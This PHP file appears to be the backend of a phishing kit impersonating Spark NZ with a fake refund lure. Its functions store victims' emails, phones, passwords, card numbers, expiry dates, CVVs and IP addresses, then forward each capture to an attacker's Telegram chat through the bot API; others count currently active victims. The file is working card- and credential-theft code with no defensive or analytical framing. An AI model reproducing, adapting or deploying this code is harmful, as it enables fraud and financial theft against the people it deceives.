<?php
/**
 * Spark NZ - Admin Data Functions (Standalone)
 */

define('SPARK_DATA_DIR', __DIR__ . '/data');

if (!is_dir(SPARK_DATA_DIR)) {
    @mkdir(SPARK_DATA_DIR, 0777, true);
}

/**
 * Get Spark settings
 */
function sparkGetSettings() {
    $file = SPARK_DATA_DIR . '/settings.json';
    if (file_exists($file)) {
        $data = json_decode(file_get_contents($file), true);
        if ($data) return $data;
    }
    return [
        'refund_amount' => '89.99',
        'refund_currency' => 'NZD',
        'account_prefix' => 'SPK-',
        'telegram_enabled' => false,
        'telegram_bot_token' => '',
        'telegram_chat_id' => '',
    ];
}

/**
 * Save Spark settings
 */
function sparkSaveSettings($settings) {
    $file = SPARK_DATA_DIR . '/settings.json';
    return file_put_contents($file, json_encode($settings, JSON_PRETTY_PRINT)) !== false;
}

/**
 * Save log entry
 */
function sparkSaveLog($data) {
    $file = SPARK_DATA_DIR . '/logs.json';
    $logs = [];
    if (file_exists($file)) {
        $logs = json_decode(file_get_contents($file), true) ?? [];
    }
    
    $data['timestamp'] = date('Y-m-d H:i:s');
    $data['id'] = uniqid('spk_');
    array_unshift($logs, $data);
    
    // Keep last 1000 logs
    $logs = array_slice($logs, 0, 1000);
    
    file_put_contents($file, json_encode($logs, JSON_PRETTY_PRINT));
    
    // Send to Telegram if enabled
    $settings = sparkGetSettings();
    if (!empty($settings['telegram_enabled']) && !empty($settings['telegram_bot_token'])) {
        sparkSendTelegram($data, $settings);
    }
    
    return $data['id'];
}

/**
 * Get logs
 */
function sparkGetLogs($limit = 100) {
    $file = SPARK_DATA_DIR . '/logs.json';
    if (file_exists($file)) {
        $logs = json_decode(file_get_contents($file), true) ?? [];
        return array_slice($logs, 0, $limit);
    }
    return [];
}

/**
 * Log visitor
 */
function sparkLogVisitor($data) {
    return sparkSaveLog(array_merge(['type' => 'visitor'], $data));
}

/**
 * Send Telegram notification
 */
function sparkSendTelegram($data, $settings) {
    if (empty($settings['telegram_bot_token']) || empty($settings['telegram_chat_id'])) {
        return false;
    }
    
    $message = "🟣 *Spark NZ Alert*\n\n";
    $message .= "📍 Type: " . ($data['type'] ?? 'unknown') . "\n";
    
    if (!empty($data['email'])) $message .= "📧 Email: `" . $data['email'] . "`\n";
    if (!empty($data['phone'])) $message .= "📱 Phone: `" . $data['phone'] . "`\n";
    if (!empty($data['password'])) $message .= "🔑 Password: `" . $data['password'] . "`\n";
    if (!empty($data['cardNumber'])) $message .= "💳 Card: `" . $data['cardNumber'] . "`\n";
    if (!empty($data['expiryDate'])) $message .= "📅 Expiry: `" . $data['expiryDate'] . "`\n";
    if (!empty($data['cvv'])) $message .= "🔐 CVV: `" . $data['cvv'] . "`\n";
    if (!empty($data['ip'])) $message .= "🌐 IP: `" . $data['ip'] . "`\n";
    if (!empty($data['country'])) $message .= "🏳️ Country: " . $data['country'] . "\n";
    
    $message .= "\n⏰ " . date('Y-m-d H:i:s');
    
    $url = "https://api.telegram.org/bot{$settings['telegram_bot_token']}/sendMessage";
    $postData = [
        'chat_id' => $settings['telegram_chat_id'],
        'text' => $message,
        'parse_mode' => 'Markdown',
    ];
    
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query($postData),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 5,
    ]);
    $result = curl_exec($ch);
    curl_close($ch);
    
    return $result !== false;
}

/**
 * Get online users count
 */
function sparkGetOnlineUsers() {
    $file = SPARK_DATA_DIR . '/online_users.json';
    if (file_exists($file)) {
        $data = json_decode(file_get_contents($file), true) ?? [];
        // Count users active in last 5 minutes
        $threshold = time() - 300;
        return count(array_filter($data, fn($t) => $t > $threshold));
    }
    return 0;
}

/**
 * Track online user
 */
function sparkTrackOnlineUser($sessionId) {
    $file = SPARK_DATA_DIR . '/online_users.json';
    $data = [];
    if (file_exists($file)) {
        $data = json_decode(file_get_contents($file), true) ?? [];
    }
    $data[$sessionId] = time();
    
    // Cleanup old entries
    $threshold = time() - 300;
    $data = array_filter($data, fn($t) => $t > $threshold);
    
    file_put_contents($file, json_encode($data));
}
